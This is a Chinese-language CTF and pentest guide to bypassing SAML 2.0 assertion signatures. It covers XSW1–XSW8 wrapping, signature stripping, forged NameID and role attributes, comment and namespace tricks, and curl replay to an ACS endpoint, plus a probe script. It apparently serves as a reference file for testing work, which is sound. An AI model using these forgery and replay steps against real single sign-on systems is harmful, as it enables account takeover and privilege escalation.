---
title: SAML 断言签名绕过与 XSW 攻击
categories: ["web"]
topics: ["SAML 2.0", "XML Signature Wrapping", "断言篡改", "SSO 认证绕过"]
signals: ["SAMLResponse", "XSW", "Assertion", "SignatureValue", "NameID"]
load_when: 登录流程出现 SAMLResponse、ACS 回调或 SSO 断言，需要绕过 XML 签名或篡改身份时
---

# SAML 断言签名绕过与 XSW 攻击

> **适用版本**：SAML 2.0 Web Browser SSO（POST / Redirect 绑定）；实际行为取决于 SP 使用的 XML 解析器与签名库，最终以目标环境实测为准。
> **最后更新**：2026-12-05
> **覆盖**：XSW1–XSW8 构造族、签名引用与断言分离、NameID 与属性篡改、XML 注释与命名空间技巧、SAML Raider 工作流。
> **参考**：OASIS SAML 2.0 Core、W3C XMLDSig、SAML Raider 官方文档，见文末。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage
第一信号：登录请求体里出现 `SAMLResponse=`（通常是 base64 + URL 编码），或 URL 里出现 `SAMLRequest=` / `RelayState`。此时真正的问题不是"能不能登录"，而是"签名到底覆盖了哪个节点，业务又读了哪个节点"。

五分钟命令清单（把 Burp 里保存的原始请求存成 `req.txt`）：

```bash
# 1) 取出并解码 SAMLResponse（POST 绑定）
python3 - <<'PY'
import base64, urllib.parse
raw = open('req.txt').read()
b64 = raw.split('SAMLResponse=')[1].split('&')[0]
open('saml.xml','wb').write(base64.b64decode(urllib.parse.unquote(b64)))
print('bytes:', len(open('saml.xml','rb').read()))
PY
# 2) 结构化查看：先看 Response 直接子元素有哪些
xmllint --format saml.xml | sed -n '1,120p'
# 3) 断言数量、ID 与签名引用目标是否指向同一节点
grep -cE '<(saml:)?Assertion[ >]' saml.xml
grep -oE 'ID="[^"]+"' saml.xml
grep -oE 'URI="#[^"]+"' saml.xml
# 4) 签名算法与证书来源
grep -oE '<(ds:)?(SignatureMethod|DigestMethod|X509Certificate)' saml.xml
# 5) 60 秒排除"根本不验签"：删掉整段 Signature 后重放
python3 -c 'import re;d=open("saml.xml").read();open("unsigned.xml","w").write(re.sub(r"<(ds:)?Signature\b.*?</(ds:)?Signature>","",d,flags=re.S))'
```

把 `unsigned.xml` 重新 base64 后 URL 编码，POST 回 ACS（断言消费者服务）。如果仍能登录，问题根本不在 XSW，而在"未验签"，直接改 NameID 即可。

| 现象 | 推断 |
| --- | --- |
| POST 体只有 `SAMLResponse`，URL 上有 `RelayState` | 典型 POST 绑定，焦点在断言解析路径 |
| `ds:Signature` 位于 `samlp:Response` 层而非 `saml:Assertion` 层 | 只签外层，断言可整体替换 |
| 删除 Signature 后仍登录成功 | SP 未验签，直接改 NameID / 属性 |
| 篡改 `NotOnOrAfter` 后仍通过 | 条件（Conditions）未校验，可重放或延长票据 |
| 响应 HTTP 200 但报 `Invalid signature` | 错误被吞，要看 302 目标与 Set-Cookie 变化 |
| 同一断言重复 POST 都成功 | 缺 InResponseTo 与 OneTimeUse 校验 |
| XML 里出现两个以上 Assertion 且 ID 不同 | XSW 的天然温床 |
| 报错来自 XML 解析层（如 `Error parsing`） | 可能转 XXE / 实体注入面 |

先立三个基线，否则后面全部误判：①原样重放是否成功；②删签名是否成功；③改一个无害字段（如 `AttributeValue` 末尾空格）是否仍成功。

## 核心知识点

### 1. 一次 SAML POST 登录里的可变对象
- `samlp:Response`：状态码、Issuer、可选签名、一个或多个 Assertion。
- `saml:Assertion`：Issuer、Subject/NameID、Conditions、AuthnStatement、AttributeStatement。
- 签名对象由 `ds:Reference@URI="#id"` 指定，规范要求它指向被签名元素的 ID。
- 于是存在两个"真相"：验签代码解析哪个节点，业务代码读取哪个节点。XSW 全族都建立在这个错位上。

```xml
<samlp:Response ID="_r1" ...>
  <saml:Assertion ID="_a1">
    <saml:Subject><saml:NameID>alice@corp</saml:NameID></saml:Subject>
  </saml:Assertion>
  <ds:Signature>
    <ds:SignedInfo><ds:Reference URI="#_a1">...</ds:Reference></ds:SignedInfo>
    <ds:SignatureValue>...</ds:SignatureValue>
  </ds:Signature>
</samlp:Response>
```

上面这份是"合法且正常"的：签名覆盖 `_a1`。如果业务代码取 `//Assertion[1]` 而插入顺序可控，就取到了伪造节点。

### 2. 签名引用与断言分离：XSW 的成立条件
- 成立三要素：a) 校验器按 `Reference URI` 定位节点（或只取"第一个 Signature"）；b) 业务逻辑按"第一个 Assertion"或另一条 XPath 取节点；c) 两者不是同一节点。
- 规范的结构约束：Assertion 被签时 Signature 必须挂在 Assertion 下；Response 被签时挂在 Response 下。XSW 就是在破坏这条约束后制造畸形文档。
- 判定方法：数 Assertion 个数，比对 `Reference URI` 与实际业务读取路径（拿不到源码就靠"换哪个节点的 NameID 会生效"反推）。
- 两条错位轴：位置错位（同级、父子、兄弟、`Extensions` 内）与 ID 错位（复制 ID、改大小写、重复属性）。

### 3. XSW1–XSW8 构造族
| 变体 | 结构动作 | 期望效果 |
| --- | --- | --- |
| XSW1 | 伪造 Assertion 插到 Response 内、原签名 Assertion 保留在后 | 业务取首个伪造断言，验签命中后置原断言 |
| XSW2 | 伪造与原断言同级，签名元素被移出原断言 | 绕过"Signature 必须是子元素"的检查 |
| XSW3 | 原签名断言被搬进伪造断言内部作为子元素 | 业务读外层伪造断言，验签命中内层原断言 |
| XSW4 | 伪造断言内部再嵌一份带原 ID 的副本 | 针对按 ID 全局查找的实现 |
| XSW5 | 修改原断言 ID，签名挪到伪造断言一侧 | 让 URI 与业务读取彻底错位 |
| XSW6 | 签名元素从原断言移到同级，原断言 ID 保持 | 验签命中原断言，业务读被改写的伪造断言 |
| XSW7 | 伪造断言藏在 `samlp:Extensions` 里 | 绕过只看 Assertion 子节点的解析 |
| XSW8 | 原签名断言被塞进 `ds:Object` 内部 | 验签可达，业务遍历时不可见 |

编号在不同资料与工具版本中有差异，SAML Raider 内置 payload 带注释，逐条试比背编号更可靠。哪条生效完全取决于目标库的 XPath 写法，"八条全打一遍"是最省时间的做法。

### 4. NameID、属性与 Conditions 的篡改面
- NameID 是身份本体：改成 `admin`、`administrator@corp`、目标管理员邮箱是最直接的提权点。
- AttributeStatement 里的 `role`、`group`、`isAdmin`、`memberOf` 往往直接喂给授权逻辑。
- Conditions 的 `NotBefore` / `NotOnOrAfter` / `AudienceRestriction` 若不校验，可重放、可跨 SP 复用。
- 若签名只覆盖 Response 不覆盖 Assertion，上述字段全部可直接改，不需要 XSW。
- 反向思路：不是所有系统都用 NameID 授权，先找 `/api/me` 之类的端点确认哪个字段被当真。

```xml
<saml:Assertion ID="_evil">
  <saml:Subject><saml:NameID Format="...emailAddress">admin@corp</saml:NameID></saml:Subject>
  <saml:AttributeStatement>
    <saml:Attribute Name="role"><saml:AttributeValue>admin</saml:AttributeValue></saml:Attribute>
  </saml:AttributeStatement>
</saml:Assertion>
```

### 5. XML 注释、命名空间与解析器差异
- 注释截断/拼接：`<NameID>admin<!---->@corp</NameID>` 在"去注释后比较"与"按原串比较"的实现间产生分歧。
- 默认命名空间 vs 前缀命名空间：`<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion">` 与 `<saml:Assertion>` 在 `//Assertion` 与 `//saml:Assertion` 两类 XPath 下匹配结果不同（需实测目标库）。
- 属性名大小写与重复：`ID=` 与 `id=`，重复出现时"取首个"还是"取末个"因解析器而异。
- CDATA 包裹的 NameID 与普通文本在某些比较逻辑下不等价。
- 实体与 DOCTYPE：有些 SP 直接 `lxml.etree.parse` 且未禁用实体，可能是 XXE 入口，值得另开一条支线。

### 6. SAML Raider 的定位与操作路径
- Burp 扩展（BApp Store 安装），Proxy 里拦截含 `SAMLResponse` 的请求。
- `Certificates` 页：导入 IdP 公钥证书用于验签观察；导入自签证书+私钥用于重签（仅当 SP 不校验证书链/指纹时有效）。
- 右键菜单 → `SAML Raider` → 选 `Send to SAML Raider` 或直接选 XSW payload。
- `Edit` 页可改 NameID / 属性后点 `Apply Signature` 重签（需私钥）。
- payload 只是模板，必须按目标 XML 的 ID 与命名空间重新生成；直接套用常因 ID 不匹配而无反应。

## 攻击链与解题流程

### Step 1 解码与保真重放
**目的**：拿到可重复、逐字节可控的请求样本，确认基线可登录。
**命令**：
```bash
python3 - <<'PY'
import base64, urllib.parse
raw = open('req.txt').read()
b64 = raw.split('SAMLResponse=')[1].split('&')[0]
open('saml.xml','wb').write(base64.b64decode(urllib.parse.unquote(b64)))
PY
```
**前提**：能从 Burp/浏览器导出原始请求；会话未过期。
**失败分支**：padding 错 → 先 URL 解码再 base64；Redirect 绑定是 raw deflate，用 `zlib.decompress(data, -15)`。

### Step 2 判定签名模型
**目的**：确定签名覆盖的节点，枚举业务可能读取的节点候选。
**命令**：
```bash
xmllint --xpath '//*[local-name()="Reference"]/@URI' saml.xml
xmllint --xpath 'count(//*[local-name()="Assertion"])' saml.xml
xmllint --xpath '//*[local-name()="Signature"]/parent::*' saml.xml
```
**前提**：XML 可正常解析；否则先修畸形再谈签名。
**失败分支**：完全没有 Signature → 走"未验签"分支直接改 NameID；Signature 只在 Response 层 → 优先换断言内容而非 XSW。

### Step 3 生成候选 XSW
**目的**：用 8 个变体覆盖不同解析错位，而不是赌一条。
**命令**：SAML Raider 右键 payload 逐个轮回；或用脚本改写 XML 后重新 base64。
**前提**：已知原断言 ID；原签名块必须完整保留，字节不要改动。
**失败分支**：全部报解析错误 → 目标可能拒绝多断言，转向属性/条件篡改或 XXE。

### Step 4 重放并读业务信号
**目的**：把"验签通过"和"身份生效"分开看。
**命令**：
```bash
curl -i -s -X POST 'https://target/saml/acs' \
  --data-urlencode 'SAMLResponse@resp.b64' --data 'RelayState=/dashboard'
```
**前提**：ACS 路径与 RelayState 正确，Content-Type 为 `application/x-www-form-urlencoded`。
**失败分支**：302 回登录页 = 验签失败；302 到 /dashboard 但 cookie 仍是旧用户 = 会话未换，清 cookie 重试。

### Step 5 落地与验证边界
**目的**：确认拿到的是目标身份，而非仅"登录成功"。
**命令**：访问 `/admin`、`/api/me`，解码返回的 JWT 或读 Set-Cookie。
**前提**：存在可区分权限的端点。
**失败分支**：登录成功但权限不变 → NameID 不是授权主键，转改 role/group 属性，或换 XSW 变体让属性块生效。

## 常见变体与绕过
- 未签名断言：直接删除 `ds:Signature`，最快的一枪。
- 仅 Response 签名：把 Assertion 整体替换为伪造块，签名仍合法。
- 签名后改字段：签名未覆盖 NameID 时的常规操作，无需 XSW。
- 注释注入：`admin<!---->@corp`、`admin@corp<!--x-->` 制造"校验值与使用值不一致"。
- 命名空间混淆：伪造断言用默认命名空间，绕过 `//saml:Assertion` 类查询。
- 重复 ID：同一 ID 出现两次，验签与业务各取一份。
- `Extensions` 藏匿：部分实现只遍历 Assertion 子节点，忽略 Extensions。
- 压缩差异：Redirect 绑定的 deflate 层可能被 WAF 跳过检测。
- 时间条件宽松：`NotOnOrAfter` 未校验时长期票据 + 重放。
- Audience 未校验：一个 SP 的断言直接打另一个 SP。
- 证书校验缺失：SP 只比对 Issuer 字符串、不验证书链，可用自签证书重签。
- 算法降级：把 `rsa-sha256` 改成 `hmac-sha1` 并用公开证书当密钥（类似 JWT 算法混淆，需实测库支持）。

## 工具与脚本模板
### 依赖与版本
| 组件 | 用途 | 版本/获取 |
| --- | --- | --- |
| python3 | 编解码与 XML 改写 | 系统自带即可 |
| lxml | 保留命名空间的解析与序列化 | `pip install lxml`，版本以实际安装为准 |
| signxml | 生成/校验 XMLDSig 用于本地对照 | 兼容性需实测 |
| openssl | 证书、私钥、指纹处理 | 系统自带 |
| xmllint | XPath 查询与格式化 | libxml2-utils |
| Burp Suite + SAML Raider | 交互式 payload 与重签 | BApp Store，版本需实测 |
| samltest.id | 自建 IdP/SP 的对照环境 | 在线服务 |

重打包一条命令（改完 XML 后）：

```bash
python3 -c 'import base64,urllib.parse,sys;d=open("saml.xml","rb").read();print("SAMLResponse="+urllib.parse.quote(base64.b64encode(d).decode()))' > resp.body
curl -i -s -X POST 'https://target/saml/acs' -H 'Content-Type: application/x-www-form-urlencoded' --data @resp.body
```

### 脚本模板：列出引用关系并生成 XSW1 骨架

```python
#!/usr/bin/env python3
# xsw_probe.py —— 解码 SAMLResponse，打印 ID/Reference 对应关系
import base64, sys, urllib.parse
from lxml import etree

NS = {"samlp": "urn:oasis:names:tc:SAML:2.0:protocol",
      "saml": "urn:oasis:names:tc:SAML:2.0:assertion",
      "ds": "http://www.w3.org/2000/09/xmldsig#"}

def load(path):
    raw = open(path).read()
    if "SAMLResponse=" in raw:
        raw = urllib.parse.unquote(raw.split("SAMLResponse=")[1].split("&")[0])
    return etree.fromstring(base64.b64decode(raw))

root = load(sys.argv[1] if len(sys.argv) > 1 else "req.txt")
ids = root.xpath("//saml:Assertion/@ID", namespaces=NS)
refs = root.xpath("//ds:Reference/@URI", namespaces=NS)
print("assertion ids:", ids)
print("reference uris:", refs)
print("signed node is first assertion:", bool(ids) and refs and refs[0] == "#" + ids[0])
print("assertion count:", len(ids), "| signature parents:",
      [etree.QName(p).localname for p in root.xpath("//ds:Signature/..")])
```

## 易错点与验证
| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 base64 解码了已 URL 编码的串 | `binascii.Error: Incorrect padding` | 先 `urllib.parse.unquote` 再解 base64 |
| 改写 XML 时引入多余空白 | 验签失败但结构看起来没变 | 只改文本节点，签名块字节保持原样 |
| 改了 NameID 但没改 Reference 指向的节点 | 仍然登录为原用户 | 打印 `//Assertion[1]` 的 NameID 与 URI 指向节点对比 |
| 以为 200 就是成功 | 页面其实是错误提示 | 看 302 Location、Set-Cookie、`/api/me` 的 sub |
| 忽略 Cookie 残留 | 新断言被旧会话覆盖 | 清空 cookie jar 后重放 |
| 断言 ID 重复导致解析歧义 | 有时生效有时不生效 | `grep -o 'ID="[^"]*"' saml.xml | sort | uniq -d` |
| 把 Redirect 绑定当 POST 处理 | 解码出乱码 | 判断 `SAMLRequest` 是否 deflate 压缩 |
| payload 直接套用工具模板 | 工具显示已修改但服务端无变化 | 核对生成 XML 里的 ID 是否与原断言一致 |

## 进阶方向
- 签名规范化（c14n）差异：注释、命名空间声明位置、属性顺序都可能造成"验签通过但内容不同"。
- ID 唯一性校验缺失：同一文档内重复 ID 是很多 XSW 变体的根，值得单独构造。
- SP 实现差异矩阵：Java（OpenSAML）、Python（python3-saml）、PHP（simplesamlphp）、Go 的 XPath 与反序列化行为各异，逐库做对照。
- Golden SAML：拿到 IdP 签名私钥后可以为任意用户签发合法断言，属于权限持久化而非绕过。
- 与 XXE、SSRF（SAML 元数据拉取）、重放窗口组合，形成完整攻击面。
- 防御视角：强制校验 Reference URI 指向业务实际读取的节点、拒绝多断言、禁用 DTD、开启 Audience 与 InResponseTo 校验。

## 参考来源
1. OASIS SAML 2.0 Core — https://docs.oasis-open.org/security/saml/v2.0/saml-core-2.0-os.pdf（访问于 2026-12-05）
2. W3C XML Signature Syntax and Processing 1.1 — https://www.w3.org/TR/xmldsig-core1/（访问于 2026-12-05）
3. W3C Exclusive XML Canonicalization — https://www.w3.org/TR/xml-exc-c14n/（访问于 2026-12-05）
4. SAML Raider (Compass Security) — https://github.com/CompassSecurity/SAMLRaider（访问于 2026-12-05）
5. OWASP SAML Security Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/SAML_Security_Cheat_Sheet.html（访问于 2026-12-05）
6. On Breaking SAML: Be Whoever You Want to Be (USENIX Security) — https://www.usenix.org/conference/usenixsecurity12/technical-sessions/presentation/somorovsky（访问于 2026-12-05）
7. SAMLtest.id 在线 IdP/SP 测试 — https://samltest.id/（访问于 2026-12-05）
8. HackTricks SAML Attacks — https://book.hacktricks.wiki/en/pentesting-web/saml-attacks/saml-basics.html（访问于 2026-12-05）
9. Duo: The Beer Drinker's Guide to SAML — https://duo.com/blog/the-beer-drinkers-guide-to-saml（访问于 2026-12-05）
